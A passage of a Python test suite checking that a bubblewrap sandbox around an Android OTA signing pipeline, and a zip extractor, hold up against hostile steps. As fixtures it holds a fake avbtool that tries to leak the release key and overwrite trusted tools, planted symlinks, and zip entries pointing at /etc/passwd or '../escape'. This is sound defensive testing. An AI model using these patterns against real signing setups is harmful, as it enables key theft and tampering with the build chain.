    with open(path) as f:
        return f.read()


def bwrap_works():
    if not shutil.which("bwrap"):
        return False
    p = subprocess.run(["bwrap", "--ro-bind", "/", "/", "--unshare-all", "--", "/bin/true"], capture_output=True)
    return p.returncode == 0


@unittest.skipUnless(bwrap_works(), "needs bubblewrap with user namespaces")
class Sandboxes(unittest.TestCase):
    """signing/sandbox.sh: no sandboxed step may write anything the signing shell runs, trusts or writes through."""

    def setUp(self):
        self.home = tempfile.mkdtemp()
        self.scr = os.path.join(self.home, "scr.x")
        self.tools = os.path.join(self.home, "tools.x", "otatools")
        self.safe = os.path.join(self.home, "safe.x")
        self.keys = os.path.join(self.home, "keys")
        for d in (self.scr, os.path.join(self.tools, "bin"), self.safe, os.path.join(self.keys, "apex")):
            os.makedirs(d)
        self.mkdir_tool = os.path.join(self.tools, "bin", "mkdir")
        with open(self.mkdir_tool, "w") as f:
            f.write("#!/bin/sh\nexec /bin/mkdir \"$@\"\n")
        os.chmod(self.mkdir_tool, 0o755)
        with open(os.path.join(self.keys, "releasekey.pk8"), "w") as f:
            f.write("SECRET")
        self.payload = os.path.join(self.keys, "apex", "com.x.pem")
        with open(self.payload, "w") as f:
            f.write("PAYLOAD")
        self.ours = os.path.join(self.safe, "ours")
        with open(self.ours, "w") as f:
            f.write("a" * 64 + "\n")
        # a stand-in avbtool: copies its --key to --output and tries to reach everything else
        avb = os.path.join(self.tools, "bin", "avbtool")
        with open(avb, "w") as f:
            f.write("#!/bin/sh\n"
                    "[ \"$1\" = extract_public_key ] || exit 2\n"
                    "cat \"$3\" > \"$5\"\n"
                    f"cat {self.keys}/releasekey.pk8 >> \"$5\" 2>/dev/null\n"
                    f"echo planted >> {self.ours} 2>/dev/null\n"
                    f"echo planted > {self.mkdir_tool} 2>/dev/null\n"
                    "exit 0\n")
        os.chmod(avb, 0o755)

    def tearDown(self):
        subprocess.run(["chmod", "-R", "u+w", self.home])
        shutil.rmtree(self.home)

    def run_sh(self, script, *args):
        env = {"PATH": "/usr/bin:/bin", "SIGNHOME": self.home, "SCR": self.scr, "TOOLS": self.tools,
               "SAFE": self.safe, "KEYS": self.keys}
        return subprocess.run(["bash", "-c", f'set -eu; . "{SANDBOX}"; ' + script, "sh", *args],
                              capture_output=True, text=True, env=env)

    def test_sandboxed_step_cannot_write_into_otatools_bin(self):
        before = read(self.mkdir_tool)
        p = self.run_sh('s=$(new_scratch); sandboxed "$s" sh -c \'echo "#!/bin/sh" > "$0/bin/mkdir"; '
                        'echo evil > "$0/bin/evil"; echo ok > ok\' "$TOOLS" || true; cat "$s/ok"')
        self.assertEqual(read(self.mkdir_tool), before)
        self.assertFalse(os.path.exists(os.path.join(self.tools, "bin", "evil")))
        self.assertEqual(p.stdout, "ok\n", p.stderr)          # the sandbox ran; its scratch dir is its writable place

    def test_sandboxed_step_runs_otatools_but_sees_no_keys(self):
        p = self.run_sh('sandboxed "$(new_scratch)" sh -c \'command -v mkdir; cat "$0"/releasekey.pk8 || echo nokeys\' "$KEYS"')
        self.assertIn(self.mkdir_tool, p.stdout)
        self.assertIn("nokeys", p.stdout)
        self.assertNotIn("SECRET", p.stdout)

    def test_sandbox_cannot_modify_our_digest_list(self):
        p = self.run_sh('sandboxed "$(new_scratch)" sh -c \'echo "$(printf b%.0s $(seq 64))" >> "$0" || echo refused; '
                        'ls "$0" || echo hidden\' "$SAFE/ours"')
        self.assertEqual(read(self.ours), "a" * 64 + "\n")
        self.assertIn("hidden", p.stdout)

    def test_each_step_gets_a_fresh_scratch_dir(self):
        # a step plants a link where the next step's input would go; the next scratch dir doesn't have it
        p = self.run_sh('a=$(new_scratch); sandboxed "$a" ln -s "$SAFE/ours" "$a/signed.zip"; '
                        'b=$(new_scratch); [ "$a" != "$b" ] && [ ! -e "$b/signed.zip" ] && echo fresh')
        self.assertIn("fresh", p.stdout, p.stderr)

    def test_symlink_planted_at_signed_zip_is_refused(self):
        target = os.path.join(self.home, "target")
        with open(target, "w") as f:
            f.write("keep")
        src = os.path.join(self.home, "src.zip")
        with open(src, "w") as f:
            f.write("zip")
        # the shell must not write through a link a sandbox left, nor read one as a step's output
        p = self.run_sh('s=$(new_scratch); sandboxed "$s" ln -s "$1" "$s/signed.zip"; '
                        'if put_file "$2" "$s/signed.zip"; then echo wrote; fi; '
                        'if take_file "$s/signed.zip"; then echo took; fi; '
                        'sandboxed "$s" ln -s "$1" "$s/dangling-target-gone"; rm -f "$1.none"; '
                        'sandboxed "$s" ln -s "$1.none" "$s/img.zip"; '
                        'if put_file "$2" "$s/img.zip"; then echo wrote2; fi; echo done', target, src)
        self.assertIn("done", p.stdout, p.stderr)
        self.assertNotIn("wrote", p.stdout)
        self.assertNotIn("took", p.stdout)
        self.assertEqual(read(target), "keep")
        self.assertFalse(os.path.exists(target + ".none"))

    def test_sandboxed_refuses_a_dir_that_is_not_a_fresh_scratch(self):
        p = self.run_sh('sandboxed "$SAFE" true && echo ran || echo refused')
        self.assertIn("refused", p.stdout)

    def test_ro_path_is_read_only(self):
        ref = os.path.join(self.home, "ref.x")
        os.makedirs(ref)
        with open(os.path.join(ref, "a"), "w") as f:
            f.write("verified")
        p = self.run_sh('sandboxed "$(new_scratch)" --ro "$1" sh -c \'cat "$0/a"; echo x > "$0/a" || echo refused\' "$1"', ref)
        self.assertIn("verified", p.stdout)
        self.assertIn("refused", p.stdout)
        self.assertEqual(read(os.path.join(ref, "a")), "verified")

    def test_the_recipe_in_the_signing_home_is_visible_where_a_step_runs_it(self):
        # sandboxed hides the signing home; the first 24.0 rehearsal had this checkout there, and flattening found no script
        rec = os.path.join(self.home, "LordOS-bridge", "signing")
        os.makedirs(rec)
        with open(os.path.join(rec, "x.py"), "w") as f:
            f.write("print('ran')")
        p = self.run_sh('sandboxed "$(new_scratch)" --ro "$1" python3 -I "$1/x.py"', rec)
        self.assertEqual(p.stdout, "ran\n", p.stderr)
        for line in read(SIGN).splitlines():
            if line.startswith("sandboxed") and "$HERE/" in line:
                self.assertIn('--ro "$HERE/signing"', line)

    def test_pubkey_sandbox_sees_one_key_and_writes_only_its_scratch(self):
        p = self.run_sh('s=$(new_scratch); pubkey_sandbox "$1" "$s"; take_file "$s/pubkey"; cat "$s/pubkey"', self.payload)
        self.assertEqual(p.returncode, 0, p.stderr)
        self.assertEqual(p.stdout, "PAYLOAD")
        self.assertEqual(read(self.ours), "a" * 64 + "\n")
        self.assertNotIn("planted", read(self.mkdir_tool))

    def test_signing_sandbox_sees_the_password_file_in_dev_shm(self):
        # the passphrase file sits in /dev/shm; a --dev /dev after its bind hid it, and the releasetools prompted
        pw = tempfile.mkdtemp(dir="/dev/shm")
        try:
            with open(os.path.join(pw, "pw"), "w") as f:
                f.write("[[[ x ]]] key\n")
            work = os.path.join(self.home, "work.x")
            os.makedirs(os.path.join(work, "tmp"))
            p = self.run_sh(f'WORK={work}; signing_sandbox "$1" "$2" /bin/sh -c \'cat "$ANDROID_PW_FILE"\'', self.keys, pw)
            self.assertEqual(p.returncode, 0, p.stderr)
            self.assertEqual(p.stdout, "[[[ x ]]] key\n")
        finally:
            shutil.rmtree(pw)

    def test_sign_sh_never_runs_otatools_outside_a_sandbox(self):
        text = read(SIGN)
        paths = re.findall(r"^\s*(?:export\s+)?PATH=(\S*)", text, re.M)
        self.assertEqual(paths, ["/usr/bin:/bin:/usr/sbin:/sbin"])
        self.assertNotIn("otatools/bin", text)
        self.assertIn('ours=$SAFE/ours', text)
        # the otatools' own apksigner prints another format, which reads as "unsigned": Debian's, by its path
        self.assertEqual(re.findall(r"(\S*apksigner) verify", text), ["/usr/bin/apksigner"])
        self.assertNotIn('"$WORK" "$WORK"', text)              # only signing_sandbox (sandbox.sh) binds WORK
        for n, line in enumerate(text.splitlines(), 1):
            code = line.split("#", 1)[0]
            for tool in ("avbtool", "sign_target_files_apks", "add_img_to_target_files", "img_from_target_files",
                         "apksigner verify", "debugfs -R"):
                if re.search(rf"(^|[\s;(|&/]){re.escape(tool)}\b", code):
                    self.assertRegex(code, r"(sandboxed|signing_sandbox|pubkey_sandbox)\b", f"sign.sh:{n}: {line}")


class ExtractZip(unittest.TestCase):
    def setUp(self):
        self.d = tempfile.mkdtemp()
        self.zip = os.path.join(self.d, "a.zip")
        with zipfile.ZipFile(self.zip, "w") as z:
            z.writestr("dir/f", "data")
            z.writestr(symlink_info("link"), "/etc/passwd")

    def tearDown(self):
        shutil.rmtree(self.d)

    def run_x(self, src, dest):
        return subprocess.run([sys.executable, "-I", EXTRACT, src, dest], capture_output=True, text=True)

    def test_extracts_regular_files_only(self):
        dest = os.path.join(self.d, "out")
        p = self.run_x(self.zip, dest)
        self.assertEqual(p.returncode, 0, p.stderr)
        self.assertEqual(read(os.path.join(dest, "dir", "f")), "data")
        self.assertFalse(os.path.islink(os.path.join(dest, "link")))

    def test_symlink_destination_refused(self):
        real = os.path.join(self.d, "real")
        os.makedirs(real)
        dest = os.path.join(self.d, "out")
        os.symlink(real, dest)
        p = self.run_x(self.zip, dest)
        self.assertNotEqual(p.returncode, 0)
        self.assertEqual(os.listdir(real), [])

    def test_symlink_source_refused(self):
        ln = os.path.join(self.d, "ln.zip")
        os.symlink(self.zip, ln)
        p = self.run_x(ln, os.path.join(self.d, "out"))
        self.assertNotEqual(p.returncode, 0)

    def test_existing_destination_with_files_refused(self):
        dest = os.path.join(self.d, "out")
        os.makedirs(os.path.join(dest, "dir"))
        os.symlink("/tmp", os.path.join(dest, "dir", "f"))
        p = self.run_x(self.zip, dest)
        self.assertNotEqual(p.returncode, 0)

    def test_traversal_refused(self):
        bad = os.path.join(self.d, "bad.zip")
        with zipfile.ZipFile(bad, "w") as z:
            z.writestr("../escape", "x")
        p = self.run_x(bad, os.path.join(self.d, "out"))
        self.assertNotEqual(p.returncode, 0)
        self.assertFalse(os.path.exists(os.path.join(self.d, "escape")))


if __name__ == "__main__":
    unittest.main(verbosity=1)
